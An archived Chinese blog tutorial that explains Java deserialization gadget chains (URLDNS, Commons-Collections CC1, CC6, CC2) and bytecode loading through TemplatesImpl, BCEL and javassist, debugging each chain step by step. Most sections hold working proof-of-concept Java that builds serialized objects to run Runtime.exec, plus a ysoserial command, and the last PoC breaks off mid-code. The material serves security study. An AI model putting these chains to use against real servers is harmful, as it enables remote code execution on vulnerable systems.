---
title: java反序列化_CC链
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/01/28/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96_CC%E9%93%BE
published_at: '2024-01-27'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: java反序列化_CC链1.序列化和反序列化和其他语言一样 序列化：对象 -> 字符串反序列化：字符串 -> 对象 这里我们将一个对象 weber 序列化到AsaL1n.bin这个文件里面去 12345678910111213141516171819202122package
  org.example;import ja...
license: 版权归原作者所有
content_hash: sha256:8e4ff89ed4241e82f231b858e371ff5592247d82796bd471019e1e116dd2c1eb
---

> **原文标题**：java反序列化_CC链
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/01/28/java%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96_CC%E9%93%BE>
> **发布日期**：2024-01-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 1.序列化和反序列化

和其他语言一样

> 序列化：对象 -> 字符串
> 反序列化：字符串 -> 对象

这里我们将一个对象 weber 序列化到AsaL1n.bin这个文件里面去

```java
package org.example;

import java.io.*;
import java.lang.reflect.InvocationTargetException;

public class Main {
    public static void main(String[] args) throws NoSuchMethodException, InvocationTargetException, IllegalAccessException, IOException {
    people weber = new people("AsaL1n",20);
        try(ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("AsaL1n.bin"))){
            oos.writeObject(weber);//序列化
        }catch (IOException e){
            e.printStackTrace();//存在错误就抛出存在的问题
        } }
    }
    class people implements java.io.Serializable{
    public String name;
    public int age;
    people(String name,int age){
    this.name=name;
    this.age=age;
    }
    }
```

看到文件夹下出现了对应的bin文件，使用SerializationDumper工具去查看

![image-20240122150500088](./images/01.webp)

可以看到我们的weber对象被序列化到这个字符串中去了，储存了weber对象的成员值。

我们便可以通过这个对象，将我们原先的weber反序列化出来

```java
package org.example;

import java.io.*;
import java.lang.reflect.InvocationTargetException;

public class Main {
    public static void main(String[] args) throws NoSuchMethodException, InvocationTargetException, IllegalAccessException, IOException {
        try (ObjectInputStream ois = new ObjectInputStream(new FileInputStream("AsaL1n.bin"))) {
            people test1 = (people) ois.readObject();//执行反序列化
            System.out.println("Name: " + test1.name);
            System.out.println("Age: " + test1.age);
        } catch (IOException | ClassNotFoundException e) {
            e.printStackTrace();
        }
    }
    }

    class people implements java.io.Serializable{
    public String name;
    public int age;
    people(String name,int age){
    this.name=name;
    this.age=age;
    }
    }
```

运行结果

![image-20240122150845950](./images/02.webp)

可以看到我们序列化的数据反序列化之后又回到了原来的那个对象

## 2.writeObject和readobject

这两个函数是用来执行序列化和反序列化的操作的，由于java特性的存在，每个类都可以重写这两个函数，从而实现对应的功能

重写writeObject方法

```java
package org.example;
import java.io.*;
import java.lang.reflect.InvocationTargetException;

public class Main {
    public static void main(String[] args) throws NoSuchMethodException, InvocationTargetException, IllegalAccessException, IOException, ClassNotFoundException {
        people weber = new people("AsaL1n", 20);
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("AsaL1n.bin"));
       weber.writeObject(oos);
    }
}
class people implements java.io.Serializable{
    public String name;
    public int age;
    people(String name,int age){
    this.name=name;
    this.age=age;
    }
    public void writeObject(java.io.ObjectOutputStream s) throws IOException, ClassNotFoundException {
        s.writeObject(this);
   s.writeObject("hello world");
    s.close();
    }
    public void readObject(java.io.ObjectInputStream s) throws IOException, ClassNotFoundException {
        s.defaultReadObject();
        String message = (String) s.readObject();
        System.out.println(message);

    }
    }
```

可以看到我们已经将hello world这句话写入到序列化的结果去

![image-20240122163710079](./images/03.webp)

## 3.第一个反序列化链子URLDNS

最简单的链子，利用的是java的一些内置类，运行的结果不是rce，只是一次dns请求。

```java
public class urldns {
    public static void main(String[] args) throws Exception{
        HashMap<URL, Integer> hashMap = new HashMap<>();
        URL url = new URL("http://vjhdvb.dnslog.cn");
        Class c = url.getClass();
        Field hashCodeField = c.getDeclaredField("hashCode");
        hashCodeField.setAccessible(true);
        hashCodeField.set(url,1);
        hashMap.put(url,1);
        hashCodeField.set(url,-1);
        serialize(hashMap);
        unserialize("urldns.bin");
    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("urldns.bin"));
        oos.writeObject(obj);
    }
    public static Object unserialize(String Filename) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

我们对着调试下，先构造一个urldns.bin在本地，然后反序列化调试一下

构造的hashmap的链子，先走到hashmap的readobject方法这里

![image-20240123141525306](./images/04.webp)

走到putval方法这里

![image-20240123141724205](./images/05.webp)

然后走到里面的hash方法这里

![image-20240123142043666](./images/06.webp)

可以看到会寻找k类下的hashcode方法，这里我们的k是url成员类，所以寻找的是url类里的hashcode方法

继续调试下去

![image-20240123142214264](./images/07.webp)

来到了这个handler.hashcode这里，进入了urlstreamHandler里面

![image-20240123142301527](./images/08.webp)

最后会来到gethostAddress这里，然后到InetAddress.getByName

可以看到这里进行了一次host的获取，也就是访问了一次我们的url，urldns链子到这里就结束了

![image-20240123142358260](./images/09.webp)

可以看到访问记录

![image-20240123142646002](./images/10.webp)

链子思路是

```
hashmap.readobject->putval->URL.hashCode()->URLStreamHandler.hashCode() ->URLStreamHandler.getHostAddress()-> InetAddress.getByName
```

payload要先用反射强制将url的hashcode设置为-1，这样才能在反序列化的时候触发计算hashcode，触发urldns链子

ysoserial命令

```
java -jar ysoserial.jar URLDNS http://9wjw37.dnslog.cn > urldns.bin
```

## 4.CC1

### 1.transformers

![image-20240123193334621](./images/11.webp)

整个接口就这点东西

定义由将一个对象转换为另一个对象的类实现的函数器接口。这就是一个转换器，在后面我们进行回调的时候会用上实现了这个接口的类

### 2.TransformedMap

将一个map去修饰之后添加变换后的对象，将可以执⾏⼀个回调。

![image-20240123195746948](./images/12.webp)

其中keyTransformer是处理新元素的Key的回调，valueTransformer是处理新元素的value的回调。

### 3.ConstantTransformer

不执行验证的构造函数

![image-20240123201244785](./images/13.webp)

这个类实现了transformers接口,在构造的时候获取这个对象，然后再回调的时候返回这个对象

### 4.InvokerTransformer

获取传入的方法的名字，方法的参数

![](./images/14.webp)

重点在他的回调函数里面

![image-20240123202945588](./images/15.webp)

这里将取出来的对象做一个任意方法调用，也就是我们攻击的重点

### 5.demo

这里借用p神的demo做一个实例

```java
public class CC1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.getRuntime()),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"C:/Windows/System32/calc.exe"})};
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
        outerMap.put("test", "xxxx");
    }
}
```

> java版本需要在8u72以下能复现成功，我最开始用的8u211,我说怎么复现不了

通过ConstantTransformer，回调的时候获取了Runtime.getruntime这个对象，通过InvokerTransformer调用获取的对象里面的exec这个函数，然后执行calc.exe

p神的demo里面将outermap作一个转换map，往里面put新的值的时候触发回调

我们在最后两句打上断点，调试看看

![image-20240123204033440](./images/16.webp)

在这里已经触发这个transformers方法了

![image-20240123204221091](./images/17.webp)

这里获取了我们put的键值

![image-20240123204321423](./images/18.webp)

![image-20240123204348837](./images/19.webp)

这里遍历所有key，进行一个transform

但是我们里面原来就已经存在塞入的命令

![image-20240123204504450](./images/20.webp)

这里就触发了任意方法调用

![image-20240123204620215](./images/21.webp)

成功rce

### 6.poc编写

显然这个demo不能被我们直接利用，cc1里面使用了一个类 sun.reflect.annotation.AnnotationInvocationHandler

```java
private void readObject(ObjectInputStream var1) throws IOException, ClassNotFoundException {
    var1.defaultReadObject();
    AnnotationType var2 = null;
    try {
        var2 = AnnotationType.getInstance(this.type);
    } catch (IllegalArgumentException var9) {
        throw new InvalidObjectException("Non-annotation type in annotation serial stream");
    }
    Map var3 = var2.memberTypes();
    Iterator var4 = this.memberValues.entrySet().iterator();

    while(var4.hasNext()) {
        Entry var5 = (Entry)var4.next();
        String var6 = (String)var5.getKey();
        Class var7 = (Class)var3.get(var6);
        if (var7 != null) {
            Object var8 = var5.getValue();
            if (!var7.isInstance(var8) && !(var8 instanceof ExceptionProxy)) {
                var5.setValue((new AnnotationTypeMismatchExceptionProxy(var8.getClass() + "[" + var8 + "]")).setMember((Method)var2.members().get(var6)));
            }
        }
    }
}
```

注意到

```java
if (!var7.isInstance(var8) && !(var8 instanceof ExceptionProxy)) {
                   var5.setValue((new AnnotationTypeMismatchExceptionProxy(var8.getClass() + "[" + var8 + "]")).setMember((Method)var2.members().get(var6)));
               }
```

这里进行了一个setvalue的操作，和我们的put有相似的地方

看这个类的构造函数

```java
AnnotationInvocationHandler(Class<? extends Annotation> var1, Map<String, Object> var2) {
     Class[] var3 = var1.getInterfaces();
     if (var1.isAnnotation() && var3.length == 1 && var3[0] == Annotation.class) {
         this.type = var1;
         this.memberValues = var2;
     } else {
         throw new AnnotationFormatError("Attempt to create proxy for a non-annotation type.");
     }
 }
```

构造poc

其中的getruntime方法不能直接获得，因为没有实现Serializable接口，需要通过反射的方法去获取

```java
public class CC1 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),//通过反射的方法
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc.exe"})};

        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        innerMap.put("value","xxxx")
        Map outerMap = TransformedMap.decorate(innerMap, null, transformerChain);
//        outerMap.put("test", "xxxx");
        Class test = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct=test.getDeclaredConstructor(Class.class,Map.class);
        construct.setAccessible(true);
        Object obj = construct.newInstance(Retention.class,outerMap);
        //序列化
  ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(obj);
        oos.close();
        //反序列化
        ByteArrayInputStream bain = new ByteArrayInputStream(barr.toByteArray());
        ObjectInputStream ois = new ObjectInputStream(bain);
        ois.readObject();
        ois.close();
    }
}
```

其中有这个比较特殊，sun.reflect.annotation.AnnotationInvocationHandler在set的时候有一个判断var7，添加了这句话才能通过

```
innerMap.put("value","xxxx")
```

p神是这样解释的

![image-20240123212055258](./images/22.webp)

### 7.利用

> jdk<8u72

在8u72之后，设置了一个新的linkhashmap进行操作，不对我们构建的恶意数据操作，也就没有这个链子了

## 5.Lazymap构造

cc1链子的另一种写法是利用了Lazymap去写，看一下lazymap

```java
public Object get(Object key) {
    // create value for key if key is not currently in the map
    if (map.containsKey(key) == false) {
        Object value = factory.transform(key);
        map.put(key, value);
        return value;
    }
    return map.get(key);
}
```

可以看到有一个向map里面put key和value的动作，完美符合我们需要

但是lazymap不是随便就会触发，他只有在触发map的get方法，同时找不到对应的值的时候会触发

大神们发现了一个方法，可以使用AnnotationInvocationHandler的invoke去触发这个方法

```java
public Object invoke(Object var1, Method var2, Object[] var3) {
    String var4 = var2.getName();
    Class[] var5 = var2.getParameterTypes();
    if (var4.equals("equals") && var5.length == 1 && var5[0] == Object.class) {
        return this.equalsImpl(var3[0]);
    } else if (var5.length != 0) {
        throw new AssertionError("Too many parameters for an annotation method");
    } else {
        switch (var4) {
            case "toString":
                return this.toStringImpl();
            case "hashCode":
                return this.hashCodeImpl();
            case "annotationType":
                return this.type;
            default:
                Object var6 = this.memberValues.get(var4);//这里有一个get
                if (var6 == null) {
                    throw new IncompleteAnnotationException(this.type, var4);
                } else if (var6 instanceof ExceptionProxy) {
                    throw ((ExceptionProxy)var6).generateException();
                } else {
                    if (var6.getClass().isArray() && Array.getLength(var6) != 0) {
                        var6 = this.cloneArray(var6);
                    }

                    return var6;
                }
        }
    }
}
```

### 对象代理

在这里链子蛮清楚了，invoke触发lazymap的put，然后触发hashmap，后面的触发思路就和cc1原来的一样了

但是这里触发invoke需要用到java的对象代理

使用一个类里面的内置方法的时候，需要使用对象代理，将这个方法劫持出来，也就是

```java
Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new
Class[] {Map.class}, handler);
```

第二个参数是我们需要代理的对象集合，第三个是一个实现了InvocationHandler接口的对象，要求包含了代理的逻辑

在AnnotationInvocationHandler这个类里面，实际上只要对这个进行代理，就会进入到invoke方法里面，触发我们的get方法，进而完成进一步操作

### 构造poc

```java
Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[] {
                        String.class,
                        Class[].class }, new Object[] { "getRuntime",
                        new Class[0] }),
                new InvokerTransformer("invoke", new Class[] {
                        Object.class,
                        Object[].class }, new Object[] { null, new
                        Object[0] }),
                new InvokerTransformer("exec", new Class[] { String.class
                },
                        new String[] { "calc.exe" }),
        };

        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();
        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
        Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
        construct.setAccessible(true);
//前面都是类似的，这里需要使用lazymap作为转换的修饰，在上面利用的是TransformedMap

       //创建一个新的AnnotationInvocationHandler实例，并将Retention.class和outerMap作为参数传递给它。
      InvocationHandler handler = (InvocationHandler)
                construct.newInstance(Retention.class, outerMap);

        // 创建对象代理
        Map proxyMap = (Map)
                Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[] {Map.class},
                        handler);
        //创建新的对象，作为序列化的东西
        handler = (InvocationHandler)
                construct.newInstance(Retention.class, proxyMap);
```

### 其他

由于我们在map里面早就塞入了恶意的Transformer，所以只要后面使用了任何map的方法，都会被proxy捕捉触发invoke，从而触发我们的恶意代码

## 6.CC6

这个是一个相对来说高版本的是ommons-collections这个库中相对⽐较通⽤的利⽤ 链，所以先学习这个

cc6使用的是TiedMapEntry

### TiedMapEntry

```java
public int hashCode() {
        Object value = getValue();
        return (getKey() == null ? 0 : getKey().hashCode()) ^
               (value == null ? 0 : value.hashCode());
    }
```

他的hashcode方法里面有一个value.hashCode()

```java
public Object getValue() {
    return map.get(key);
}
```

目标就是触发这个hashcode

p神发现可以从java.util.HashMap#readObject方法里面找到hashcode

```java
static final int hash(Object key) {
    int h;
    return (key == null) ? 0 : (h = key.hashCode()) ^ (h >>> 16);
}
```

理一下链子

触发hash(key)，调用hashmap的hash方法，触发key.hashcode，触发TiedMapEntry的hashcode方法，触发lazymap的getvalue，然后就是触发之前的lazymap链子了

```java
Transformer[] transformers = new Transformer[]{
               new ConstantTransformer(Runtime.class),
               new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
               new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
               new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
       };
       ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
       HashMap<Object,Object> map = new HashMap<>();
       Map<Object,Object> lazymap = LazyMap.decorate(map,chainedTransformer);//恶意的lazymap对象
       TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");//恶意的对象
       map.put(tiedMapEntry,"value");
```

然而反序列化的时候失败了，调试一下

![image-20240124155116291](./images/23.webp)

成功进入我们tiedMapEntry的hashcode中

![image-20240124155159437](./images/24.webp)

触发Lazymap的get方法的时候出现了问题，我们的map.containsKey(key) 值不为false，没有办法触发回调，也就没有成功rce

需要修改这个值为false

根据调试，直接从map中吧这个值给remove掉

![image-20240124160339203](./images/25.webp)

成功rce！

这里弹出两个计算器是执行我们的map。put的时候，会自动触发一次hash方法，导致我们的利用链子被提前执行

### poc

```java
public class CC6 {
    public static void main(String[] args) throws Exception {
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> map = new HashMap<>();
        Map<Object,Object> lazymap = LazyMap.decorate(map,chainedTransformer);//恶意的lazymap对象
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");//恶意的对象
        map.put(tiedMapEntry,"value");//调用了一次hash，触发了恶意链
        map.remove("aaa");
        serialize(map);

        unserialize("ser.bin");

    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

### 其他

ysoserial的CC6中利用的是hashset

## 7.CC2——PriorityQueue

> 试着独立的去分析一条链子

### poc

```java
package org.example.CC;

import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class CC2 {
    public static void main(String[] args) throws Exception{
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        TransformingComparator transformingComparator = new TransformingComparator(new ConstantTransformer(1));
        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);
        priorityQueue.add(1);
        priorityQueue.add(2);
        Class c = transformingComparator.getClass();
        Field transformerField = c.getDeclaredField("transformer");
        transformerField.setAccessible(true);
        transformerField.set(transformingComparator,chainedTransformer);
        serialize(priorityQueue);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws Exception {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }

    public static Object unserialize(String Filename) throws Exception {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

### 调试

看看这个类的readobject方法

```java
private void readObject(java.io.ObjectInputStream s)
      throws java.io.IOException, ClassNotFoundException {
      // Read in size, and any hidden stuff
      s.defaultReadObject();

      // Read in (and discard) array length
      s.readInt();

      queue = new Object[size];

      // Read in all elements.
      for (int i = 0; i < size; i++)
          queue[i] = s.readObject();

      // Elements are guaranteed to be in "proper order", but the
      // spec has never explained what that might be.
      heapify();
  }
```

查看heapify

```java
private void heapify() {
       for (int i = (size >>> 1) - 1; i >= 0; i--)
           siftDown(i, (E) queue[i]);
   }
```

继续走下去

```java
private void siftDown(int k, E x) {
      if (comparator != null)
          siftDownUsingComparator(k, x);
      else
          siftDownComparable(k, x);
  }
```

这里的comparator显然不等于null

```java
private void siftDownUsingComparator(int k, E x) {
    int half = size >>> 1;
    while (k < half) {
        int child = (k << 1) + 1;
        Object c = queue[child];
        int right = child + 1;
        if (right < size &&
            comparator.compare((E) c, (E) queue[right]) > 0)
            c = queue[child = right];
        if (comparator.compare(x, (E) c) <= 0)
            break;
        queue[k] = c;
        k = child;
    }
    queue[k] = x;
}
```

> 这里比较复杂了，对于java菜鸡来说其实比较难看懂

这段代码实现了一个类似队列排序的操作，我们主要看这里

```java
if (comparator.compare(x, (E) c) <= 0)
```

打个断点调试一下

![image-20240124172108327](./images/26.webp)

可以看到关键是这个compare函数

### PriorityQueue

这是一个优先队列，其中根据优先级处理对象，默认情况下按照自然顺序储存对象

在反序列化的时候，会根据数值的不同，对队列进行排序

然后触发回调，我们可以调试一下看看

![image-20240124173329838](./images/27.webp)

可以看到`Comparator`是一个接口，compare是它的抽象方法；

我们的恶意TransformingComparator正好实现了这个方法

调用了this.transformer.transform()继而触发回调函数

![image-20240124174017115](./images/28.webp)

注意到这个函数需要两个参数，所以我们需要add两个参数入队

这里回调了两次，故会弹出两次计算器

## 8.字节码

java字节码（Bytecode）是指java虚拟机执行实现的一类指令，一般储存在.class文件里面。

### URLClassLoader

继承自**classloader**，可以指定一串路径，然后在路径下面寻找要加载的类。这个类加载器如果没有指定的话父类加载器也是AppClassLoader

一般情况下根据前面配置的path去加载对应的.class

有三种寻找方式

```java
URL未以斜杠 / 结尾，则认为是一个JAR文件，使用 JarLoader 来寻找类，即为在Jar包中寻找.class文件
URL以斜杠 / 结尾，且协议名是 file ，则使用 FileLoader 来寻找类，即为在本地文件系统中寻找.class文件
URL以斜杠 / 结尾，且协议名不是 file ，则使用最基础的 Loader 来寻找类
```

本地起一个玩一下

```java
class Hello {
    public Hello(){
        System.out.println("Hello World");
    }
}
```

用python起一个环境

![image-20240125164950890](./images/29.webp)

然后远程加载

```java
public class Main {
    public static void main(String[] args) throws MalformedURLException, ClassNotFoundException, InstantiationException, IllegalAccessException, NoSuchMethodException {
        URL[] urls ={new URL("http://127.0.0.1:8000/")};
        URLClassLoader loader = URLClassLoader.newInstance(urls);
        Class clazz=loader.loadClass("Hello");
        clazz.getMethod("hello").invoke();

        }
    }
```

可以看到确实有请求的记录，也确实加载成功了

如果能够控制classloadr的路径，我们就可以加载远程的字节码

### defineClass

如果一个类加载器收到了类加载的请求，它首先不会自己去尝试加载这个类，而是把这个请求委派给父类加载器去完成，每一个层次的类加载器都是如此，因此所有的加载请求最终都应该传送到顶层的启动类加载器中，只有当父加载器反馈自己无法完成这个加载请求时，子加载器才会尝试自己去加载。

defineclass的作用是将一段字节流转换成一个真正的java类。

只有显示的调用构造函数，这个类的初始化代码才能执行。

### TemplatesImpl

这个类利用到了define方法

```java
static final class TransletClassLoader extends ClassLoader {
     private final Map<String,Class> _loadedExternalExtensionFunctions;

      TransletClassLoader(ClassLoader parent) {
          super(parent);
         _loadedExternalExtensionFunctions = null;
     }

     TransletClassLoader(ClassLoader parent,Map<String, Class> mapEF) {
         super(parent);
         _loadedExternalExtensionFunctions = mapEF;
     }

     public Class<?> loadClass(String name) throws ClassNotFoundException {
         Class<?> ret = null;
         // The _loadedExternalExtensionFunctions will be empty when the
         // SecurityManager is not set and the FSP is turned off
         if (_loadedExternalExtensionFunctions != null) {
             ret = _loadedExternalExtensionFunctions.get(name);
         }
         if (ret == null) {
             ret = super.loadClass(name);
         }
         return ret;
      }

     /**
      * Access to final protected superclass member from outer class.
      */
     Class defineClass(final byte[] b) {
         return defineClass(null, b, 0, b.length);
     }
 }
```

重写了defineclass方法，但是没有特殊表达作用域，这意味这个方法可以被直接哪来调用。

看看有那些方法调用了这个玩也

```java
defineClass<-TransletClassLoader<-defineTransletClasses<-getTransletInstance<-newTransformer<-getOutputProperties
```

> 直接对着函数名字ctrl-f，爽找

如果能触发这个方法，就能完成加载任意字节码从而达到rce等操作

同时加载的字节码是有要求的

p神是这样描述的

![image-20240125174221429](./images/30.webp)

动态加载字节码

```java
byte[] code =
Base64.getDecoder().decode("yv66vgAAADQAIQoABgASCQATABQIABUKABYAFwcAGAcAGQEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBAApFeGNlcHRpb25zBwAaAQCmKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEABjxpbml0PgEAAygpVgEAClNvdXJjZUZpbGUBABdIZWxsb1RlbXBsYXRlc0ltcGwuamF2YQwADgAPBwAbDAAcAB0BABNIZWxsbyBUZW1wbGF0ZXNJbXBsBwAeDAAfACABABJIZWxsb1RlbXBsYXRlc0ltcGwBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQA5Y29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL1RyYW5zbGV0RXhjZXB0aW9uAQAQamF2YS9sYW5nL1N5c3RlbQEAA291dAEAFUxqYXZhL2lvL1ByaW50U3RyZWFtOwEAE2phdmEvaW8vUHJpbnRTdHJlYW0BAAdwcmludGxuAQAVKExqYXZhL2xhbmcvU3RyaW5nOylWACEABQAGAAAAAAADAAEABwAIAAIACQAAABkAAAADAAAAAbEAAAABAAoAAAAGAAEAAAAIAAsAAAAEAAEADAABAAcADQACAAkAAAAZAAAABAAAAAGxAAAAAQAKAAAABgABAAAACgALAAAABAABAAwAAQAOAA8AAQAJAAAALQACAAEAAAANKrcAAbIAAhIDtgAEsQAAAAEACgAAAA4AAwAAAA0ABAAOAAwA
DwABABAAAAACABE=");
TemplatesImpl obj = new TemplatesImpl();
setFieldValue(obj, "_bytecodes", new byte[][] {code});
setFieldValue(obj, "_name", "HelloTemplatesImpl");
setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
obj.newTransformer();
                           //来自p神的代码，我复现不成功
```

### BCEL ClassLoader

BCEL是一个Java处理字节码的库，主要用于分析、创建、操纵Java class文件

我们可以利用BCEL原生提供的两个类来利用， Repository 和 Utility

```java
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.bcel.internal.classfile.Utility;
import com.sun.org.apache.bcel.internal.Repository;
 public class HelloBCEL {
   public static void main(String []args) throws Exception {
     JavaClass cls = Repository.lookupClass(evil.Hello.class);
     String code = Utility.encode(cls.getBytes(), true);
     System.out.println(code);
}
}
```

构建一个恶意类

```java
public class bad extends AbstractTranslet {
    public bad() throws IOException {
        Runtime.getRuntime().exec("calc");
    }

    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {
    }

    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {
    }
}
```

我们可以加载一下看看

```java
public static void main(String[] args) throws Exception {
        JavaClass cls = Repository.lookupClass(bad.class);
        String code = Utility.encode(cls.getBytes(), true);
        System.out.println(code);
        new ClassLoader().loadClass(code).newInstance();
    }
```

成功执行了calc命令

## 9.CC2-javassist

### javassist

Javaassist 就是一个用来 处理 Java 字节码的类库。它可以在一个已经编译好的类中添加新的方法，或者是修改已有的方法

我们可以通过javassist去将我们的恶意类编译成字节码

```java
package org.example.CC;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public class hello extends AbstractTranslet {

    public hello() {
        super();
        try {
            Runtime.getRuntime().exec("calc");
        }catch (Exception e){
            e.printStackTrace();
        }
    }

    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }
}
```

### poc

> 网上找到了一篇相关的poc

```java
package org.example.CC;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ChainedTransformer;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.*;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class CC2 {
    public static void main(String[] args) throws Exception {
        //构造恶意类TestTemplatesImpl并转换为字节码
        ClassPool classPool = ClassPool.getDefault();
        CtClass ctClass = classPool.getCtClass("org.example.CC.hello");
        byte[] bytes = ctClass.toBytecode();
        System.out.println(bytes);
//        TemplatesImpl
        //反射创建TemplatesImpl
        Class<?> aClass = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
        Constructor<?> constructor = aClass.getDeclaredConstructor(new Class[]{});
        Object TemplatesImpl_instance = constructor.newInstance();

        //将恶意类的字节码设置给_bytecodes属性
        Field bytecodes = aClass.getDeclaredField("_bytecodes");
        bytecodes.setAccessible(true);
